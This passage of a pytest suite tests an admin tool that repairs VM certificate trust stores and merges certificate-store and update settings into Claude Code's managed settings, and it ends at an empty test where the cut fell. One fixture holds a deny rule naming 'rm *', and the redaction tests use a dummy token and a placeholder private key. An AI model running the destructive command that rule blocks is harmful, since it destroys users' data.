"""The kept VMs' trust stores (#816): `workshop/admin/trust_fix.py` and its remote half, offline.

The remote half's commands go through a fake `run` that answers as a VM of an older image would
and records each argument list; its files go to a temporary home. The driver's SSH goes through
a fake `Runner`."""

from __future__ import annotations

import base64
import fcntl
import hashlib
import io
import json
import os
import pwd
import re
import shlex
import signal
import subprocess
import sys
import tarfile
import time
from pathlib import Path
from subprocess import CompletedProcess
from types import SimpleNamespace

import certifi
import push_config
import pytest
import trust_fix
import trust_fix_remote
from admin_common import IDLE_HOLD_OFF_CMD, Host, RunResult

from .test_trust_stores import EMSIGN_ECC_G3, locked

ROOT = Path(__file__).resolve().parents[2]
PROBE = trust_fix.PROBE_CMD
CLEAN = Path(certifi.where()).read_text()
#: The uv tools of the fixture's VM: the image's two, and one an agent installed without certifi.
TOOLS = ("lean-lsp-mcp", "ruff", "zulip-agent-bridge")
#: Claude Code's managed settings as an image before #882 wrote them, and as one since #1811 does.
MANAGED_OLD = {"env": {"DISABLE_AUTOUPDATER": "1"}, "disableClaudeAiConnectors": True}
MANAGED_NEW = {
    "env": {
        "DISABLE_AUTOUPDATER": "1",
        "DISABLE_UPDATES": "1",
        "CLAUDE_CODE_CERT_STORE": "system",
    },
    "disableClaudeAiConnectors": True,
    "cleanupPeriodDays": 3650,
}
CLAUDE_OK = "claude: CLAUDE_CODE_CERT_STORE=system, DISABLE_UPDATES=1, and agent reads {}"


def certifi_pem(prefix: Path) -> Path:
    """Where an environment's certifi keeps its bundle: the store step 3 fixes."""
    return prefix / "lib" / "python3.12" / "site-packages" / "certifi" / "cacert.pem"


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


@pytest.fixture
def remote(tmp_path, monkeypatch):
    """The remote half, its home and /opt/certbot under tmp_path, trust_stores.py loaded as
    `main` loads it; each environment with a clean bundle, three uv tools among them; Claude
    Code's managed settings as an image since #882 writes them."""
    mod, home = trust_fix_remote, tmp_path / "home"
    tools = home / ".local" / "share" / "uv" / "tools"
    envs = {"venv": (home / "venv", "agent"), "certbot": (tmp_path / "certbot", "root")}
    for name, value in {
        "HOME": home, "BIN": home / ".local" / "bin", "TOOLS": tools, "ENVS": envs,
        "PYTHONS": home / ".local" / "share" / "uv" / "python", "CONDA": home / "miniforge",
        "CONDA_ENVS": {"base": home / "miniforge"}, "SYSTEM_CERTS": tmp_path / "certs",
        "LOCK": str(tmp_path / "trust-fix.lock"), "HOLD": str(tmp_path / "zab-idle-stop.hold"),
        "MANAGED": tmp_path / "claude-code" / "managed-settings.json",
    }.items():  # fmt: skip
        monkeypatch.setattr(mod, name, value)
    me = SimpleNamespace(pw_uid=os.getuid(), pw_gid=os.getgid())
    monkeypatch.setattr(mod, "pwd", SimpleNamespace(getpwnam=lambda name: me))
    monkeypatch.setattr(mod.platform, "machine", lambda: "x86_64")
    mod.BIN.mkdir(parents=True)
    for prefix in [p for p, _ in envs.values()] + [tools / t for t in TOOLS] + [home / "miniforge"]:
        (prefix / "bin").mkdir(parents=True)
        (prefix / "bin" / "python").touch()
        certifi_pem(prefix).parent.mkdir(parents=True)
        certifi_pem(prefix).write_text(CLEAN)
    (home / "miniforge" / "bin" / "conda").touch()
    (home / "miniforge" / "ssl").mkdir()
    (home / "miniforge" / "ssl" / "cacert.pem").write_text(CLEAN)
    mod.SYSTEM_CERTS.mkdir()
    (mod.SYSTEM_CERTS / "ca-certificates.crt").write_text(CLEAN)
    mod.MANAGED.parent.mkdir()
    mod.MANAGED.write_text(json.dumps(MANAGED_NEW))
    ts = {"__name__": "trust_stores"}
    exec(trust_fix.TRUST_STORES.read_text(), ts)  # noqa: S102 - the repository's own file
    # apt_repair.py as the driver sends it (#947)
    monkeypatch.setattr(mod, "APT_REPAIR", b64(trust_fix.APT_REPAIR.read_bytes()))
    return SimpleNamespace(mod=mod, ts=ts)


class FakeVM:
    """Answers as a VM of the Oct 19 image: ca-certificates, uv and certifi older than their
    floors, and conda's bundle with the root. Records each argument list, its user, its env."""

    def __init__(self, mod, tmp_path):
        self.mod, self.calls, self.uv, self.uvx, self.certifi = mod, [], "0.13.2", "", "2026.7.22"
        self.tarball, self.curl, self.conda = b"", (0, ""), (0, "")  # (exit, stderr)
        self.apt = {"update": (0, ""), "ca-certificates": (0, "")}  # by apt-get's last word
        self.repair = (0, "apt: nothing to repair\n")  # apt_repair.py's (exit, stdout), #947
        self.repairs = []  # (the script's bytes, its directory's mode) of each run
        self.timeouts = []  # (program, timeout) of each call
        self.store = 0  # `AGENT_READS_STORE`'s exit status: agent reads the system store
        self.bundle = mod.CONDA / "vendored.pem"  # what conda's certifi and pip return
        self.bundle.write_text(CLEAN + EMSIGN_ECC_G3)
        #: certifi's version by an environment's Python, where not `certifi`'s
        self.versions = {str(mod.TOOLS / "ruff" / "bin" / "python"): ""}

    def __call__(self, argv, *, user="root", env=None, timeout=300):
        self.calls.append((list(argv), user, dict(env or {})))
        self.timeouts.append((Path(argv[0]).name, timeout))
        out, (code, err) = "", (0, "")
        if argv[0] == "dpkg-query":
            out = "20260601~24.04.1"
        elif argv[0] == "dpkg":
            code = 1  # older than CA_FLOOR
        elif argv[0] == "apt-get":
            code, err = self.apt[argv[-1]]
        elif argv[-1].endswith("/apt_repair.py"):
            script = Path(argv[-1])
            self.repairs.append((script.read_bytes(), script.parent.stat().st_mode & 0o777))
            code, out = self.repair
        elif argv[0].endswith("/conda"):
            code, err = self.conda
        elif argv[-1] == "--version":
            version = self.uvx if argv[0].endswith("/uvx") and self.uvx else self.uv
            out = f"uv {version} (x86_64-unknown-linux-gnu)"
        elif argv[-1] == self.mod.VERSION_PY:
            out = self.versions.get(argv[-4], self.certifi)
        elif argv[-1] == self.mod.WHERE_PY:
            out = f"{self.bundle}\n{self.bundle}\n"
        elif argv[-1] == self.mod.AGENT_READS_STORE:
            code = self.store
        elif argv[0] == "curl":
            Path(argv[argv.index("-o") + 1]).write_bytes(self.tarball)
            code, err = self.curl
        elif argv[1:3] == ["pip", "install"] and "-r" in argv:  # certifi, and its bundle, new
            self.req = Path(argv[argv.index("-r") + 1]).read_text()
            python = Path(argv[argv.index("--python") + 1])
            self.versions[str(python)] = self.mod.CERTIFI
            certifi_pem(python.parent.parent).write_text(CLEAN)
        return CompletedProcess(argv, code, out, err)

    def run(self, program: str) -> list[tuple[list[str], str, dict]]:
        return [c for c in self.calls if c[0][0].endswith(program)]


def uv_tarball() -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name in ("uv", "uvx"):
            data = f"#!/bin/sh\necho {name}\n".encode()
            info = tarfile.TarInfo(f"uv-x86_64-unknown-linux-gnu/{name}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def test_the_remote_pins_are_the_repositorys():
    """deploy.sh's uv and SHA-256s, uv.lock's certifi and hashes, and build.sh's conda floors,
    `WHERE_PY` and ca-certificates floor: a pin that moves there must move here."""
    mod = trust_fix_remote
    deploy = (ROOT / "workshop" / "adminserver" / "deploy.sh").read_text()
    assert re.search(rf"^UV_VERSION={re.escape(mod.UV_VERSION)}$", deploy, re.M)
    for arch, digest in mod.UV_SHA256.items():
        assert f"\nUV_SHA256_{arch}={digest}\n" in deploy
    lock = locked()
    assert mod.CERTIFI == lock["version"] and set(mod.CERTIFI_HASHES) == lock["hashes"]
    build = (ROOT / "workshop" / "ami" / "build.sh").read_text()
    assert " ".join(f"'{s}'" for s in mod.CONDA_SPECS) in build
    assert f"WHERE_PY='{mod.WHERE_PY}'" in build
    assert mod.CA_FLOOR in build
    # #882: the managed settings' file and key, and the smoke test's read of the system store
    assert f"sudo python3 - {mod.MANAGED} <<" in build
    assert f'data["env"]["{mod.CERT_STORE}"] = "system"' in build
    assert f"SYSTEM_STORE='{mod.AGENT_READS_STORE}'" in build
    assert f'data["{mod.CLEANUP}"] = {mod.KEEP_DAYS}  #' in build  # #1811, a rollout's step
    smoke = (ROOT / "workshop" / "ami" / "build_ami.py").read_text()
    grep, ls = mod.AGENT_READS_STORE.split(" && ")
    assert f"store='{grep}'\nstore=\"$store\"' && {ls}'\n" in smoke


def test_a_dry_run_changes_nothing_and_says_what_it_would(remote, tmp_path, monkeypatch):
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    mod.MANAGED.write_text(json.dumps(MANAGED_OLD))
    before = mod.MANAGED.read_bytes()
    assert mod.step_claude(False) == "unset: would set system; DISABLE_UPDATES unset: would set 1"
    assert mod.MANAGED.read_bytes() == before
    assert mod.step_system(False) == "20260601~24.04.1: would upgrade"
    assert mod.step_uv(False, system_ok=False) == "0.13.2: would install 0.13.7"
    assert (
        mod.step_certifi(*mod.ENVS["venv"], False, uv_ok=False)
        == "2026.7.22: would install 2026.10.23"
    )
    conda = "base would update ca-certificates, certifi, pip and openssl"  # openssl: conda's own
    assert mod.step_conda(remote.ts, False, system_ok=False) == conda
    assert not [c for c in vm.calls if c[0][0] in ("apt-get", "curl") or "install" in c[0]]
    assert not list(mod.BIN.iterdir())
    lines, ok, left = mod.check(remote.ts)
    assert not ok and not left and lines[-2] == "uv 0.13.2, uvx 0.13.2"
    assert lines[-1] == f"FAILED: claude: CLAUDE_CODE_CERT_STORE is unset in {mod.MANAGED}"
    assert f"  DISTRUSTED emSign ECC Root CA - G3: {vm.bundle}" in lines


def test_the_cert_store_is_merged_keeping_every_other_key(remote, tmp_path, monkeypatch):
    """#882, criterion 2: CLAUDE_CODE_CERT_STORE=system merged into the managed settings' `env`,
    every other key kept, the file replaced whole with the image's mode; a rerun changes
    nothing; another value is replaced; the check passes only once it is there."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    other = {**MANAGED_OLD, "permissions": {"deny": ["Bash(rm *)"]}}
    mod.MANAGED.write_text(json.dumps(other))
    mod.MANAGED.chmod(0o600)
    assert not mod.check_claude()[1]
    assert mod.step_claude(True) == "unset -> system; DISABLE_UPDATES unset -> 1"
    merged = json.loads(mod.MANAGED.read_text())
    assert merged == {**other, "env": {**other["env"], **mod.WANTED}}
    assert mod.MANAGED.stat().st_mode & 0o777 == 0o644
    assert sorted(p.name for p in mod.MANAGED.parent.iterdir()) == ["managed-settings.json"]
    assert mod.check_claude() == (CLAUDE_OK.format(mod.SYSTEM_CERTS), True)
    before = mod.MANAGED.stat()
    assert mod.step_claude(True) == "system, current"  # a rerun leaves the file alone
    after = mod.MANAGED.stat()
    assert (after.st_ino, after.st_mtime_ns) == (before.st_ino, before.st_mtime_ns)
    env = {"CLAUDE_CODE_CERT_STORE": "bundled,system", "DISABLE_UPDATES": "1"}
    mod.MANAGED.write_text(json.dumps({"env": env}))  # the updates' key is there: not named
    assert mod.step_claude(False) == "bundled,system: would set system"
    assert mod.step_claude(True) == "bundled,system -> system"
    assert [c for c in vm.calls if c[0][0] != "bash"] == []  # nothing run but the check's read


def test_an_absent_managed_settings_file_is_created_and_shown_absent(remote, tmp_path, monkeypatch):
    """Review round 1 on #885, N5: no file reads `absent`, not `unset`, since the file step 5
    creates holds its key alone, without the image's other two; the check fails on no file."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    mod.MANAGED.unlink()
    mod.MANAGED.parent.rmdir()
    assert mod.check_claude() == (f"FAILED: claude: no {mod.MANAGED}", False)
    assert mod.step_claude(False) == (
        "absent: would set system; DISABLE_UPDATES absent: would set 1"
    )
    assert not mod.MANAGED.parent.exists()
    assert mod.step_claude(True) == "absent -> system; DISABLE_UPDATES absent -> 1"
    assert json.loads(mod.MANAGED.read_text()) == {"env": mod.WANTED}
    assert mod.MANAGED.stat().st_mode & 0o777 == 0o644
    assert mod.step_claude(True) == "system, current"


def test_updates_are_turned_off_on_a_vm_that_has_the_store_s_key(remote, tmp_path, monkeypatch):
    """#1413: a VM from an image since #882 lacks only DISABLE_UPDATES. The dry run says so and
    its check fails; the apply merges it, and another value (`0`) is replaced; then current."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    for value, shown in ((None, "unset"), ("0", "0"), (True, "true")):
        env = {k: v for k, v in MANAGED_NEW["env"].items() if k != "DISABLE_UPDATES"}
        env |= {} if value is None else {"DISABLE_UPDATES": value}
        mod.MANAGED.write_text(json.dumps({**MANAGED_NEW, "env": env}))
        said = f"FAILED: claude: DISABLE_UPDATES is {shown} in {mod.MANAGED}"
        assert mod.check_claude() == (said, False)
        cell = f"system, current; DISABLE_UPDATES {shown}"
        assert mod.step_claude(False) == f"{cell}: would set 1"
        assert mod.step_claude(True) == f"{cell} -> 1"
        assert json.loads(mod.MANAGED.read_text()) == MANAGED_NEW
        assert mod.step_claude(True) == "system, current" and mod.check_claude()[1]


KEPT = "kept 3650 days from now on (cleanupPeriodDays was {})"


@pytest.mark.parametrize(
    ("before", "said", "after"),
    [
        (MANAGED_OLD, KEPT.format("unset"), {**MANAGED_OLD, "cleanupPeriodDays": 3650}),
        ({"cleanupPeriodDays": 14}, KEPT.format("14"), {"cleanupPeriodDays": 3650}),
        (None, "kept 3650 days from now on (there was no managed-settings.json)",
         {"cleanupPeriodDays": 3650}),
        ("no folder", "kept 3650 days from now on (there was no managed-settings.json)",
         {"cleanupPeriodDays": 3650}),
        ("{}", KEPT.format("unset"), {"cleanupPeriodDays": 3650}),
        ({"cleanupPeriodDays": 3650, "x": 1}, "kept 3650 days, current", None),
        ({"cleanupPeriodDays": 9999}, "kept 9999 days, current", None),
        ('{"cleanupPeriodDays": 9999.0}', "kept 9999 days, current", None),
        ('{"cleanupPeriodDays": 1e4}', "kept 10000 days, current", None),
        ('{"cleanupPeriodDays": Infinity}', KEPT.format("Infinity"), {"cleanupPeriodDays": 3650}),
        ({"cleanupPeriodDays": "9999"}, KEPT.format('"9999"'), {"cleanupPeriodDays": 3650}),
        ("[]", "FAILED: {} left as it is: not a JSON object with an object `env`", None),
        ("{", "FAILED: {} left as it is: Expecting property name enclosed in double quotes: line 1 "
         "column 2 (char 1)", None),
        ("a link", "FAILED: {} left as it is: not a regular file", None),
        ("a directory", "FAILED: {} left as it is: not a regular file", None),
        ("a pipe", "FAILED: {} left as it is: not a regular file", None),
        ("a trust fix", "FAILED: a trust fix is running on this VM", None),
        ("a leftover folder", "FAILED: IsADirectoryError: [Errno 21] Is a directory: '{}.new'",
         None),
    ],
)  # fmt: skip
def test_a_rollout_has_claude_code_keep_its_transcripts(tmp_path, before, said, after):
    """#1811: `--keep-transcripts`, the file as `push_config.py` sends it, over stdin: the key set
    in the managed settings, no other key touched, a missing file created; what can't be merged
    into or written, or is being rewritten by a trust fix, left as it was (AFTER None), and
    said. A folder made for it is 0755 whatever the umask, as agent's `claude` reads the file; one
    that is there keeps its mode."""
    managed, lock = tmp_path / "claude-code" / "managed-settings.json", tmp_path / "lock"
    if before != "no folder":
        managed.parent.mkdir()
        managed.parent.chmod(0o711)
    if before == "a link":
        (tmp_path / "theirs").write_text("{}")
        managed.symlink_to(tmp_path / "theirs")
    elif before == "a directory":
        managed.mkdir()
    elif before == "a pipe":
        os.mkfifo(managed)
    elif before in ("a trust fix", "a leftover folder"):
        managed.write_text("{}")
    elif before not in (None, "no folder"):
        managed.write_text(before if isinstance(before, str) else json.dumps(before))
    if before == "a leftover folder":  # an exception, which is the line's all the same
        managed.with_name("managed-settings.json.new").mkdir()
    script = push_config.TRANSCRIPTS_SCRIPT.read_text()
    for name, path in ((str(trust_fix_remote.MANAGED), managed), (trust_fix.LOCK, lock)):
        assert f'"{name}"' in script
        script = script.replace(f'"{name}"', f'"{path}"')
    argv = [sys.executable, *push_config.TRANSCRIPTS_CMD.split("/usr/bin/python3 ")[1].split()]
    was = os.lstat(managed) if os.path.lexists(managed) else None
    with open(lock, "w") as held:
        if before == "a trust fix":
            fcntl.flock(held, fcntl.LOCK_EX)
        done = subprocess.run(  # noqa: S603
            argv, input=script, capture_output=True, text=True, check=False, timeout=30,
            umask=0o077,
        )  # fmt: skip
    assert done.stdout == f"claude transcripts: {said.format(managed)}\n", done.stderr
    assert done.returncode == said.startswith("FAILED: ")
    if after is None:
        now = os.lstat(managed)
        assert (now.st_ino, now.st_mtime_ns) == (was.st_ino, was.st_mtime_ns)
    else:
        assert json.loads(managed.read_text()) == after
        assert managed.stat().st_mode & 0o777 == 0o644
    assert managed.parent.stat().st_mode & 0o777 == (0o755 if before == "no folder" else 0o711)
    files = [p.name for p in managed.parent.iterdir() if p == managed or not p.is_dir()]
    assert files == ["managed-settings.json"]


@pytest.mark.parametrize("leftover", ["link", "dangling link", "file"])
def test_a_leftover_new_file_is_never_written_through(remote, tmp_path, monkeypatch, leftover):
    """Review round 1 on #885, N2: a path left at `managed-settings.json.new`, a link above all,
    is removed and the new file created afresh beside the managed one: the link's target is
    untouched, and the managed path ends up a regular file."""
    mod = remote.mod
    mod.MANAGED.write_text(json.dumps(MANAGED_OLD))
    new = mod.MANAGED.with_name("managed-settings.json.new")
    target = tmp_path / "elsewhere.json"
    if leftover == "link":
        target.write_text("theirs")
        target.chmod(0o600)
        new.symlink_to(target)
    elif leftover == "dangling link":
        new.symlink_to(target)
    else:
        new.write_text("half a run's")
    assert mod.step_claude(True) == "unset -> system; DISABLE_UPDATES unset -> 1"
    assert not mod.MANAGED.is_symlink() and mod.MANAGED.is_file()
    assert json.loads(mod.MANAGED.read_text())["env"]["CLAUDE_CODE_CERT_STORE"] == "system"
    assert mod.MANAGED.stat().st_mode & 0o777 == 0o644
    assert not os.path.lexists(new)
    if leftover == "link":
        assert target.read_text() == "theirs" and target.stat().st_mode & 0o777 == 0o600
    else:
        assert not target.exists()


@pytest.mark.parametrize(
    "text",
    ['{"env": {"DISABLE_AUTOUPDATER": "1"}', "[]", '{"env": ["x"]}', '{"env": null}', "\xff"],
)
def test_managed_settings_that_arent_a_json_object_are_left_alone(
    remote, tmp_path, monkeypatch, text
):
    """#882, criterion 4: a file that isn't valid JSON, or isn't an object with an object `env`,
    is refused, not overwritten, and fails the check."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    mod.MANAGED.write_bytes(text.encode("latin-1"))
    before = mod.MANAGED.read_bytes()
    for apply in (False, True):
        out = mod.step_claude(apply)
        assert out.startswith(f"FAILED: {mod.MANAGED} left as it is: "), out
    assert mod.MANAGED.read_bytes() == before
    assert sorted(p.name for p in mod.MANAGED.parent.iterdir()) == ["managed-settings.json"]
    line, ok = mod.check_claude()
    assert not ok and line.startswith(f"FAILED: claude: {mod.MANAGED}: ")
    steps = mod.run_steps(remote.ts, True)
    assert steps["claude store"].startswith("FAILED: ")  # the driver's rerun list takes it


def test_the_check_needs_agent_to_read_the_system_store(remote, tmp_path, monkeypatch):
    """#882: an empty or unreadable system store makes Claude Code fall back to its bundled
    roots, so the check reads it as agent, by the image's smoke test's own command."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    vm.store = 1
    line, ok = mod.check_claude()
    assert not ok and line == f"FAILED: claude: agent reads no certificate from {mod.SYSTEM_CERTS}"
    ((argv, user, _),) = [c for c in vm.calls if c[0][0] == "bash"]
    assert argv == ["bash", "-c", mod.AGENT_READS_STORE] and user == "agent"


def test_uv_is_replaced_only_by_the_pinned_tarball(remote, tmp_path, monkeypatch):
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.tarball = uv_tarball()
    monkeypatch.setattr(mod, "run", vm)
    monkeypatch.setitem(mod.UV_SHA256, "x86_64", "0" * 64)
    assert (
        mod.step_uv(True, system_ok=True) == "FAILED: uv 0.13.7: wrong SHA-256, nothing installed"
    )
    assert not list(mod.BIN.iterdir())
    ((curl, user, _),) = vm.run("curl")
    assert user == "root" and curl[1:4] == ["-fsSL", "--proto", "=https"]
    assert curl[-1] == mod.UV_URL.format("0.13.7", "x86_64")
    assert curl[-1].startswith("https://github.com/astral-sh/uv/releases/download/0.13.7/")
    monkeypatch.setitem(mod.UV_SHA256, "x86_64", hashlib.sha256(vm.tarball).hexdigest())
    assert mod.step_uv(True, system_ok=True) == "0.13.2 -> 0.13.2"  # the fake still answers 0.13.2
    for name in ("uv", "uvx"):
        assert (mod.BIN / name).read_text() == f"#!/bin/sh\necho {name}\n"
        assert (mod.BIN / name).stat().st_mode & 0o777 == 0o755
    vm.uv = "0.13.7"
    assert mod.step_uv(True, system_ok=True) == "0.13.7, current"
    vm.uvx = "0.13.2"  # an old uvx beside a new uv is no current uv (review round 1, N8)
    assert mod.step_uv(False, system_ok=True) == "0.13.7 (uvx 0.13.2): would install 0.13.7"


def test_certifi_goes_in_by_its_hashes_as_the_environments_owner(remote, tmp_path, monkeypatch):
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    prefix, owner = mod.ENVS["certbot"]
    assert mod.step_certifi(prefix, owner, True, uv_ok=True) == "2026.7.22 -> 2026.10.23"
    ((argv, user, env),) = [c for c in vm.calls if c[0][1:3] == ["pip", "install"]]
    assert argv[0] == str(mod.BIN / "uv") and user == "root" and env == {"UV_NO_CONFIG": "1"}
    assert argv[4:6] == ["--python", str(prefix / "bin" / "python")]
    assert "--require-hashes" in argv and "--no-deps" in argv
    # no timeout: it would kill sudo and leave uv installing past the run's lock (round 4)
    assert [t for p, t in vm.timeouts if p == "uv" and t is None] == [None]
    words = vm.req.split()
    assert words[0] == "certifi==2026.10.23"
    assert {w.removeprefix("--hash=") for w in words[1:]} == locked()["hashes"]
    assert mod.step_certifi(prefix, owner, True, uv_ok=True) == "2026.10.23, current"
    assert mod.step_certifi(tmp_path / "none", owner, True, uv_ok=True) == "absent"


@pytest.mark.parametrize("label", ["token=", "https://conda.example.org/t/"])
def test_a_token_in_uvs_error_is_redacted_before_the_error_is_cut(label):
    """Codex on #1935: cut on the VM, an error whose kept end began right after `token=` showed
    the token, which the table's redaction knows by that label. At every place of the cut."""
    secret = "A1b2C3d4" * 5
    for pad in range(120, 200):
        err = (
            f"error: Failed to fetch\n  cause: {'x' * 200}\n  cause: {label}{secret}/ {'y' * pad}\n"
        )
        said = trust_fix_remote.tail(CompletedProcess([], 2, "", err))
        report = json.dumps({"ok": False, "steps": {"venv": f"FAILED: 1 -> 2: {said}"}})
        result = trust_fix.FixResult("alice", "-", report=trust_fix.parse_report(report))
        (cell,) = [c for c in result.row() if c.startswith("FAILED: 1 -> 2: error: Failed to")]
        assert "C3d4" not in cell and cell.endswith("yyy") and len(cell) <= 296


def test_an_error_far_past_uvs_is_not_quoted_nor_cut_on_the_vm():
    """Codex on #1935: cut there, a private key lost its `END`, and showed."""
    key = "-----BEGIN PRIVATE KEY-----\n" + "b3Blbn\n" * 600 + "-----END PRIVATE KEY-----"
    said = trust_fix_remote.tail(CompletedProcess([], 2, "", f"error: x\n{key}\n"))
    assert said == "uv's error, 4262 characters, is too long to show"
    assert trust_fix_remote.tail(CompletedProcess([], 7, "", " \n")) == "exit 7"
    # and the marks are its own, none of uv's
    said = trust_fix_remote.tail(CompletedProcess([], 2, "", "error: \x02a\x03 b"))
    assert said == "\x02error: a b\x03"


def test_apt_and_conda_go_through_the_system_store(remote, tmp_path, monkeypatch):
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    mod.step_system(True)
    update, install = (c[0] for c in vm.run("apt-get"))
    assert update[-1] == "update" and install[-2:] == ["--only-upgrade", "ca-certificates"]
    assert f"DPkg::Lock::Timeout={mod.APT_LOCK_WAIT_S}" in install and mod.APT_LOCK_WAIT_S == 300
    # review round 1, B1: apt is killed only well after its lock's wait, not by a lock freed late
    assert [t for p, t in vm.timeouts if p == "apt-get"] == [mod.APT_TIMEOUT_S] * 2
    assert mod.APT_TIMEOUT_S >= mod.APT_LOCK_WAIT_S + 600
    assert mod.step_conda(remote.ts, True, system_ok=True) == "base updated"
    ((argv, user, env),) = vm.run("/conda")
    assert user == "agent" and env == {"CONDA_SSL_VERIFY": "/etc/ssl/certs/ca-certificates.crt"}
    assert argv[1:6] == ["install", "-y", "-q", "-p", str(mod.CONDA)]  # the prefix the check reads
    assert argv[-3:] == list(mod.CONDA_SPECS)
    # no timeout of its own: one would kill sudo and leave conda running (review round 2, B3)
    assert [t for p, t in vm.timeouts if p == "conda"] == [None]
    vm.bundle.write_text(CLEAN)  # the bundles conda's Python returns now lack the root
    assert mod.step_conda(remote.ts, True, system_ok=True) == "base current"


def test_apts_lock_its_kill_and_condas_failure_are_named(remote, tmp_path, monkeypatch):
    """Review round 1 on #856: a held lock shows apt's `Could not get lock` line, under the right
    label; an apt killed in its install says `dpkg --configure -a`; a conda that failed gives
    its own error."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    held = (
        "E: Could not get lock /var/lib/dpkg/lock-frontend. It is held by process 812"
        " (unattended-upgr)\nN: Be aware that removing the lock file is not a solution\n"
        "E: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), is another"
        " process using it?"
    )
    vm.apt["ca-certificates"] = (100, held)
    assert mod.step_system(True) == (
        "FAILED: apt-get install: E: Could not get lock /var/lib/dpkg/lock-frontend. It is held"
        " by process 812 (unattended-upgr)"
    )
    vm.apt["ca-certificates"] = (124, "TimeoutExpired: Command '…' timed out after 900 seconds")
    assert mod.step_system(True) == (
        "FAILED: apt-get install killed after 900 s, maybe mid-install: run "
        "`sudo dpkg --configure -a` on the VM, then rerun"
    )
    vm.conda = (
        1,
        "CondaHTTPError: HTTP 000 CONNECTION FAILED for url <https://conda.anaconda.org>",
    )
    assert mod.step_conda(remote.ts, True, system_ok=True) == (
        "FAILED: base: CondaHTTPError: HTTP 000 CONNECTION FAILED for url"
        " <https://conda.anaconda.org>"
    )


def test_an_exception_in_a_step_is_that_steps_failure(remote, tmp_path, monkeypatch):
    """Review round 1 on #856, N4: the other steps go on, and the report comes back."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.uv = "0.13.7"
    monkeypatch.setattr(mod, "run", vm)

    def broken(*args, **kwargs):
        raise PermissionError(13, "Permission denied", str(mod.BIN))

    monkeypatch.setattr(mod, "step_uv", broken)
    steps = mod.run_steps(remote.ts, True)
    assert steps["uv"] == f"FAILED: PermissionError: [Errno 13] Permission denied: '{mod.BIN}'"
    assert steps["venv"] == "2026.7.22 -> 2026.10.23"  # the others went on


def test_a_failed_apt_blocks_every_download_through_the_old_stores(remote, tmp_path, monkeypatch):
    """Codex round 1 on #856: apt fails on its lock, and /etc/ssl/certs still holds the root.
    uv's download (curl) and conda's install go through that store, and certifi's through the
    old uv's roots: all three are blocked, and nothing is downloaded or installed."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.apt["update"] = (
        100,
        "E: Could not get lock /var/lib/apt/lists/lock. It is held by process 812",
    )
    (mod.SYSTEM_CERTS / "ca-certificates.crt").write_text(CLEAN + EMSIGN_ECC_G3)
    monkeypatch.setattr(mod, "run", vm)
    steps = mod.run_steps(remote.ts, True)
    system = f"blocked, nothing installed: {mod.SYSTEM_CERTS} still holds a distrusted root"
    old_uv = "blocked, nothing installed: uv 0.13.2 still holds a distrusted root"
    assert steps == {
        "apt source": "apt: nothing to repair",  # before the update (#947)
        "ca-certificates": "FAILED: apt-get update: E: Could not get lock /var/lib/apt/lists/"
        "lock. It is held by process 812",
        "uv": system,
        **dict.fromkeys(("venv", "certbot"), old_uv),
        "uv tools": f"lean-lsp-mcp {old_uv}; ruff no certifi; zulip-agent-bridge {old_uv}",
        "conda": f"base {system}",
        "claude store": "system, current",  # downloads nothing: never blocked
    }
    assert not vm.run("curl") and not vm.run("/conda")
    assert not [c for c in vm.calls if c[0][1:3] == ["pip", "install"]]
    assert not list(mod.BIN.iterdir())


#: What apt says on the Oct 19 image while its Macaulay2 source is Launchpad's expired snapshot.
EXPIRED = (
    "E: The repository 'https://snapshot.ppa.launchpadcontent.net/macaulay2/macaulay2/ubuntu/"
    "20261018T000000Z noble Release' no longer has a Release file."
)
REMOVED = (
    "apt: removed /etc/apt/sources.list.d/macaulay2.sources, an expired"
    " snapshot.ppa.launchpadcontent.net source; held macaulay2, macaulay2-common, gfan, msolve,"
    " libmsolve3"
)


def test_the_apt_source_is_repaired_before_the_update(remote, tmp_path, monkeypatch):
    """#865's Codex 6715149461: an Oct 19 VM whose ca-certificates is old fails step 1's
    `apt-get update` on its expired Macaulay2 source, which the rollout removes only after the
    trust fix. So step 1 first runs the release's apt_repair.py as a rollout does: the driver's
    copy, as root, with the system Python in isolated mode, from a directory of root's own, and
    the update then works."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.repair = (0, REMOVED + "\n")
    monkeypatch.setattr(mod, "run", vm)
    steps = mod.run_steps(remote.ts, True)
    assert list(steps)[:2] == ["apt source", "ca-certificates"]
    assert steps["apt source"] == REMOVED
    assert steps["ca-certificates"] == "20260601~24.04.1 -> 20260601~24.04.1"  # the fake's
    programs = [Path(c[0][-1]).name if c[0][0] == sys.executable else c[0][0] for c in vm.calls]
    assert programs.index("apt_repair.py") < programs.index("apt-get")  # before the update
    ((argv, user, env),) = [c for c in vm.calls if c[0][-1].endswith("/apt_repair.py")]
    assert argv[:2] == [sys.executable, "-I"] and user == "root" and env == {}
    assert vm.repairs == [(trust_fix.APT_REPAIR.read_bytes(), 0o700)]
    assert (Path(sys.executable).name, mod.APT_TIMEOUT_S) in vm.timeouts  # apt's own bound
    assert not Path(argv[-1]).exists()  # its directory is gone with the run


def test_no_repair_on_a_dry_run_or_where_apt_doesnt_run(remote, tmp_path, monkeypatch):
